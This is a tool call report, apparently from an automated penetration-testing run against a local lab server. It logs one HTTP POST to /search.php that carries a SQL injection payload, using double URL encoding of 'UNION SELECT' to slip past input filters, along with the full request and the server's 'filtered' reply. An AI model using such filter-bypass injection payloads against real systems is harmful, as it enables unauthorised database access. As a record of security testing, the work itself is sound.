# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: union_double_encode_bypass
- **Call ID**: 3JWrAFNbeB7qlKxA0nIBMqGSCYA

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: 'username=admin''%2555%254e%2549%254f%254e%2553%2545%254c%2545%2543%2554 1-- '
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (347 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 98
Content-Type: application/x-www-form-urlencoded

username=admin%27%252555%25254e%252549%25254f%25254e%252553%252545%25254c%252545%252543%252554+1--
[info] remote 127.0.0.1:8080 is open
[info] dns: 104ns, connect: 186.383µs, server: 1.440935ms, total: 1.909531ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:347] saved to /home/djx/yakit-projects/temp/http-request-1636492638.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-1633222908.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:11:59 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
